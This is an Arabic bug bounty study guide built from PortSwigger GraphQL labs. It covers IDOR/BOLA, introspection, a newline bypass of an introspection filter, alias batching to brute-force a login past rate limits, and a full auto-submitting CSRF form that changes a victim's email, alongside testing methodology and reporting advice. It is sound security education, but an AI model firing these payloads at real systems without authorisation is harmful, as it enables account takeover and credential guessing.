# **الدليل النهائي لاختبار GraphQL في Bug Bounty**

هذا ملخص للمختبرات التي اشتغلنا عليها في PortSwigger، مع ربط كل حالة بكيفية اكتشافها واختبارها في برامج Bug Bounty الحقيقية.

الفكرة الأساسية التي يجب أن تخرج بها من هذا الفصل:

**GraphQL ليس ثغرة بحد ذاته. هو طريقة للتواصل مع API، لكن طريقة تصميم الـ Schema وتنفيذ الصلاحيات والتحقق من المدخلات قد تفتح عدة أنواع من الثغرات.**

# **1. فهم GraphQL قبل الاختبار**

في REST عادةً تتعامل مع عدة endpoints:

```
GET /api/users/1
GET /api/posts/3
POST /api/users
```

أما GraphQL فكثيرًا ما يستخدم endpoint واحدًا:

```
POST /graphql
```

وترسل داخله Query أو Mutation.

هناك نوعان أساسيان:

| النوع    | الوظيفة        | مثال                          |
| -------- | -------------- | ----------------------------- |
| Query    | قراءة البيانات | `getUser`                     |
| Mutation | تغيير البيانات | `deleteUser` أو `changeEmail` |

مثال Query:

```
query {
  getUser(id: 1) {
    username
    email
  }
}
```

مثال Mutation:

```
mutation {
  deleteUser(id: 3) {
    success
  }
}
```

**مهم:** لا تفترض أن كل API يستخدم `/graphql`. قد يكون المسار `/api` أو `/graphql/v1` أو مسارًا آخر.

# **2. جميع الحالات التي واجهناها في المختبرات**

## **الحالة الأولى: الوصول إلى منشورات خاصة عبر IDOR / BOLA**

Lab solved

**الفكرة:** التطبيق يعرض المنشورات العامة من خلال Query، لكنه لا يتحقق بشكل صحيح من صلاحية الوصول عندما تطلب منشورًا محددًا.

في المختبر، استخدمنا:

```
query {
  getAllBlogPosts {
    id
    title
  }
}
```

لاحظنا أن المنشور رقم 3 غير موجود في القائمة.

بدلًا من افتراض أنه غير موجود، جربنا الوصول إليه مباشرة:

```
query {
  getBlogPost(id: 3) {
    id
    title
    postPassword
  }
}
```

وتمكّنا من قراءة بيانات المنشور الخاص.

**ما تعلمناه:**

- عدم ظهور العنصر في القائمة لا يعني أنه محمي.
- يجب اختبار الوصول المباشر إلى كل Object.
- وجود ID متغير في GraphQL لا يعني أن المستخدم يملك صلاحية الوصول إليه.

**في Bug Bounty الحقيقي:**

ابحث عن:

- `getUser(id: ...)`
- `getOrder(id: ...)`
- `getInvoice(id: ...)`
- `getPost(id: ...)`
- `getMessage(id: ...)`

اختبر الوصول إلى بيانات حساب آخر باستخدام حسابين تملكهما أو حسابات اختبار مصرح بها.

الهدف هو اكتشاف غياب التحقق من صلاحية المستخدم على مستوى الـ Object.

التصنيف المحتمل: **Broken Access Control / IDOR / BOLA**.

## **الحالة الثانية: كشف الحقول الخاصة عبر Introspection**

Lab solved

**الفكرة:** GraphQL قد يسمح لك بمعرفة أنواع البيانات والحقول والعمليات التي يدعمها التطبيق.

هذه العملية تسمى Introspection.

استخدمنا:

```
{
  __schema {
    types {
      name
      fields {
        name
      }
    }
  }
}
```

ومن خلالها اكتشفنا أنواعًا وحقولًا لم تكن ظاهرة في واجهة الموقع.

في المختبر وجدنا:

- `getUser`
- حقولًا حساسة مرتبطة بالمستخدم.
- بيانات كلمة مرور ضمن الـ Schema.
- معرّف حساب المدير `id: 1`.

استفدنا من ذلك للوصول إلى بيانات المدير ثم استخدام الوظيفة المتاحة لحذف المستخدم المطلوب في المختبر.

**ما تعلمناه:**

Introspection تساعدك على اكتشاف سطح الهجوم، لكنها ليست وحدها ثغرة أمنية مؤكدة.

وجود حقل مثل `password` في الـ Schema لا يعني بالضرورة إمكانية قراءته؛ يجب اختبار ما إذا كان الخادم يعيد قيمته فعلًا للمستخدم غير المصرح له.

**في Bug Bounty الحقيقي:**

ابدأ باكتشاف:

- أنواع المستخدمين.
- الحقول الحساسة.
- Queries التي تعرض البيانات.
- Mutations التي تغير البيانات.
- العمليات الإدارية.
- العلاقات بين Objects.

ثم اختبر الصلاحيات على البيانات والعمليات.

## **الحالة الثالثة: اكتشاف GraphQL endpoint مخفي**

Lab solved

**الفكرة:** التطبيق لم يكشف GraphQL endpoint في الواجهة المعتادة.

وجدنا أن المسار الحقيقي كان:

```
POST /api
```

وليس `/graphql`.

حاولنا استخدام Introspection، لكن التطبيق كان يحظر بعض الكلمات أو الأنماط عبر Regex.

في المختبر، نجحنا في تجاوز الفلتر بإضافة newline في استعلام Introspection.

الفكرة كانت أن الفلتر يبحث عن صيغة معينة، بينما GraphQL parser يتعامل مع المسافات والأسطر الجديدة بطريقة تسمح بقراءة الاستعلام.

بعد اكتشاف الـ Schema، وجدنا Mutation باسم:

```
deleteOrganizationUser
```

واستخدمناها في المختبر لحذف المستخدم المطلوب.

**ما تعلمناه:**

- لا تعتمد على مسار واحد لاكتشاف GraphQL.
- قد يكون endpoint مخفيًا داخل `/api`.
- حظر Introspection لا يعني أن بقية عمليات GraphQL محمية.
- Regex filtering ليس بديلًا عن التحقق الصحيح من العمليات.

**في Bug Bounty الحقيقي:**

ابحث عن endpoint من خلال:

1. DevTools → Network.
2. ملفات JavaScript.
3. طلبات API التي يرسلها التطبيق.
4. Burp HTTP History.
5. المسارات الموجودة في توثيق التطبيق أو ملفات الـ Frontend.

إذا كانت Introspection محظورة، لا تفترض وجود ثغرة ولا تعتمد على تجاوز الفلتر وحده. اختبر العمليات المتاحة بشكل مصرح به.

## **الحالة الرابعة: تجاوز Rate Limit باستخدام GraphQL Aliases**

Lab solved

هذه من أهم الحالات التي تعلمناها.

**المشكلة:** التطبيق كان يحدد عدد طلبات تسجيل الدخول، لكن Rate Limit كان يعتمد على عدد HTTP requests وليس عدد عمليات تسجيل الدخول داخل GraphQL.

في GraphQL يمكن استخدام Aliases لتنفيذ عدة عمليات في طلب واحد.

مثال:

```
mutation {
  login1: login(username: "carlos", password: "test1") {
    success
  }

  login2: login(username: "carlos", password: "test2") {
    success
  }

  login3: login(username: "carlos", password: "test3") {
    success
  }
}
```

كل Alias يستدعي Mutation منفصلة، رغم أن جميعها داخل HTTP request واحد.

في المختبر:

- استخدمنا قائمة كلمات مرور مقدمة من المختبر.
- أنشأنا Aliases من `bruteforce0` إلى `bruteforce99`.
- أرسلناها في طلب واحد.
- وجدنا أن `bruteforce36` أعاد:

```
{
  "success": true
}
```

وكانت كلمة المرور الصحيحة:

```
zxcvbnm
```

**ما تعلمناه:**

Rate Limiting يجب أن يراقب العمليات الفعلية، وليس فقط عدد HTTP requests.

**في Bug Bounty الحقيقي:**

اختبر:

- هل يمكن إرسال عدة Login mutations في طلب واحد؟
- هل يمكن تكرار Password Reset؟
- هل يمكن تنفيذ عدة OTP verification operations؟
- هل يمكن تنفيذ عدة عمليات حساسة باستخدام Aliases؟

لا تستخدم قوائم ضخمة أو محاولات غير محدودة. ابدأ باختبار صغير داخل حدود البرنامج.

التصنيف المحتمل: **Rate Limit Bypass / Authentication Weakness**.

## **الحالة الخامسة: CSRF عبر GraphQL**

Lab solved

**الفكرة:** GraphQL API كان يقبل:

```
Content-Type: application/x-www-form-urlencoded
```

بدل الاقتصار على:

```
Content-Type: application/json
```

وهذا سمح لنا بإنشاء HTML form يرسل Mutation من متصفح الضحية.

الـ Mutation التي اختبرناها:

```
mutation changeEmail($input: ChangeEmailInput!) {
  changeEmail(input: $input) {
    email
  }
}
```

في Burp Repeater، اختبرنا تغيير البريد بصيغة URL-encoded، وكانت الاستجابة:

```
{
  "data": {
    "changeEmail": {
      "email": "hacker@hacker.com"
    }
  }
}
```

بعدها أنشأنا صفحة HTML ترسل الطلب تلقائيًا:

```
<html>
<body>
<form action="https://TARGET/graphql/v1" method="POST">
  <input type="hidden" name="query"
    value="mutation changeEmail($input: ChangeEmailInput!) { changeEmail(input: $input) { email } }">

  <input type="hidden" name="operationName" value="changeEmail">

  <input type="hidden" name="variables"
    value='{"input":{"email":"victim@attacker.com"}}'>
</form>

<script>
document.forms[0].submit();
</script>
</body>
</html>
```

رفعنا الصفحة إلى Exploit Server، ثم استخدمنا Deliver to victim.

**ما تعلمناه:**

- GraphQL لا يلغي خطر CSRF.
- قبول `application/x-www-form-urlencoded` قد يسمح بإرسال الطلب من HTML form.
- المتصفح قد يرسل Cookies تلقائيًا، لكن ذلك يعتمد على إعدادات SameSite وسياق الطلب.
- نجاح تحميل صفحة الاستغلال لا يثبت نجاح CSRF؛ يجب التأكد من حصول التغيير في الحساب.

**في Bug Bounty الحقيقي:**

اختبر العمليات التي تغير بيانات المستخدم:

- تغيير البريد الإلكتروني.
- تغيير كلمة المرور.
- تغيير إعدادات الحساب.
- إضافة أو حذف عناوين.
- تنفيذ عمليات حساسة أخرى.

تحقق من وجود CSRF protection، ومن سلوك Cookies، ومن التحقق من Origin، ومن قبول Content Types المختلفة.

التصنيف المحتمل: **CSRF** إذا ثبت أن العملية الحساسة يمكن تنفيذها من موقع خارجي دون حماية مناسبة.

# **3. جدول المراجعة السريعة**

| الحالة          | ماذا نختبر؟                | ماذا نبحث عنه؟               |
| --------------- | -------------------------- | ---------------------------- |
| IDOR / BOLA     | تغيير Object ID            | بيانات مستخدم آخر            |
| Introspection   | `__schema` و`__type`       | معلومات الـ Schema والعمليات |
| Hidden endpoint | اكتشاف مسار API            | GraphQL endpoint غير ظاهر    |
| Aliases         | عدة عمليات في Request واحد | تجاوز Rate Limit             |
| CSRF            | إرسال Mutation من HTML     | تغيير بيانات الضحية          |

# **4. منهجية اختبار GraphQL في Bug Bounty الحقيقي**

هذه أهم نقطة في الملاحظات. لا تبدأ مباشرة بالـ Payloads. اتبع هذا التسلسل.

## **GraphQL testing workflow**

1. **اكتشاف GraphQL**

   راقب طلبات التطبيق في Burp وDevTools، وابحث عن `/graphql` و`/api` و`/graphql/v1`.
2. **تحديد العمليات**

   استخرج Queries وMutations من الطلبات الفعلية، وافحص Introspection إذا كانت متاحة.
3. **اختبار صلاحيات الوصول**

   استخدم حسابين مصرحًا لك بامتلاكهما. اختبر قراءة وتعديل Objects بين الحسابين.
4. **اختبار الحقول الحساسة**

   تحقق من إمكانية قراءة حقول مثل البريد، بيانات الحساب، الرموز السرية، أو معلومات الطلبات.
5. **اختبار Mutations**

   اختبر الصلاحيات على العمليات التي تنشئ أو تعدّل أو تحذف البيانات.
6. **اختبار Rate Limits**

   تحقق من تأثير Aliases وعمليات GraphQL المتعددة على حدود الطلبات.
7. **اختبار CSRF**

   افحص Content Types المقبولة، Cookies، Origin validation، وCSRF tokens.
8. **توثيق الأثر**

   احفظ الطلب الأصلي، طلب الاختبار، الاستجابة، والحسابات المستخدمة، مع إثبات واضح للأثر.

# **5. قائمة الفحص العملية التي تستخدمها مع كل GraphQL API**

عندما تجد GraphQL endpoint في برنامج Bug Bounty، استخدم هذه القائمة:

**GraphQL testing checklist**

0/10 completed

**Endpoint discovery**

هل عثرت على كل GraphQL endpoints من طلبات التطبيق وملفات JavaScript؟

**Introspection**

هل يمكن قراءة Schema؟ وما المعلومات التي يكشفها؟

**Object authorization**

هل يمكن لحساب A الوصول إلى Object يخص حساب B؟

**Field authorization**

هل يمكن قراءة حقول حساسة لا يفترض أن يراها المستخدم؟

**Mutation authorization**

هل يمكن تنفيذ عمليات تعديل أو حذف دون صلاحية مناسبة؟

**Aliases**

هل يمكن تجميع عمليات متعددة لتجاوز حدود الطلبات؟

**Rate limiting**

هل تطبق الحدود على مستوى العملية والمستخدم، وليس HTTP request فقط؟

**CSRF**

هل يمكن تنفيذ Mutation من موقع خارجي باستخدام جلسة الضحية؟

**Input validation**

هل يتم التحقق من أنواع وقيم المدخلات؟

**Error handling**

هل تكشف الأخطاء أسماء أنواع أو حقول أو تفاصيل داخلية؟

Reset checklist

# **6. كيف تكتب تقريرًا جيدًا؟**

لا تكتب في التقرير فقط: "GraphQL endpoint is vulnerable".

يجب أن توضح:

1. **Title:** نوع الثغرة والأثر.
2. **Affected endpoint:** المسار المتأثر.
3. **Prerequisites:** هل يحتاج المهاجم إلى حساب؟
4. **Steps to reproduce:** خطوات قصيرة وواضحة.
5. **Request and response:** الطلب والاستجابة التي تثبت المشكلة.
6. **Impact:** ماذا يستطيع المهاجم فعله؟
7. **Mitigation:** كيفية إصلاح المشكلة.

مثال على تقرير BOLA:

**Title:** GraphQL BOLA allows access to another user's private order.

- الحساب A يملك طلبًا محددًا.
- الحساب B يرسل Query إلى نفس Object ID.
- الخادم يعيد بيانات الطلب الخاص بالحساب A.
- السبب: غياب التحقق من ملكية الـ Object على مستوى الخادم.

لا تستخدم بيانات مستخدمين حقيقيين لإثبات الثغرة؛ حسابات الاختبار التي تملكها كافية لإثباتها.

# **7. أهم الدروس التي يجب ألا تنساها**

هذه النقاط هي خلاصة الفصل:

- **GraphQL endpoint واحد لا يعني أن سطح الهجوم صغير.** قد يحتوي على عشرات Queries وMutations.
- **إخفاء الحقول ليس حماية.** يجب فرض الصلاحيات على الخادم.
- **Introspection ليست الثغرة دائمًا.** الأهم هو ما يمكن فعله بعد اكتشاف الـ Schema.
- **كل Object يحتاج Authorization.** لا يكفي التحقق من أن المستخدم مسجل الدخول.
- **كل Mutation تحتاج Authorization مناسبًا.**
- **Rate Limit يجب أن يحسب العمليات الفعلية.** لا يعتمد فقط على عدد HTTP requests.
- **CSRF ممكن مع GraphQL.** خصوصًا عندما تقبل API صيغًا يمكن إرسالها من HTML forms.
- **الاستجابة 200 لا تعني نجاح العملية.** افحص محتوى JSON والنتيجة الفعلية.
- **الاختبار الناجح يحتاج إثبات أثر واضح.** لا تعتمد على التخمين أو مجرد وجود حقل حساس.

## **ما الذي أريدك أن تفعله في أول GraphQL Bug Bounty؟**

عندما تجد GraphQL API داخل Scope مصرح به:

1. التقط طلبًا حقيقيًا من التطبيق في Burp.
2. افهم Query أو Mutation والـ Variables.
3. أنشئ قائمة بالعمليات والـ Objects والحقول.
4. ابدأ باختبار BOLA وField Authorization باستخدام حسابين تملكهما.
5. اختبر Mutations الحساسة.
6. افحص Aliases وRate Limiting باختبارات صغيرة.
7. افحص CSRF على العمليات التي تغيّر البيانات.
8. وثّق فقط النتائج التي أثبتت أثرًا أمنيًا حقيقيًا.

**نصيحتي:** في أولى محاولاتك الواقعية، أعطِ الأولوية لـ BOLA وBroken Access Control. المختبر الذي حللناه للوصول إلى المنشور الخاص يعلّمك نمطًا مهمًا جدًا: لا تثق في أن التطبيق يحمي البيانات لمجرد أنه لا يعرضها في الواجهة.

وهذا الفصل أصبح عندك الآن ليس مجرد مجموعة Payloads، بل منهجية لاختبار GraphQL في تطبيقات حقيقية.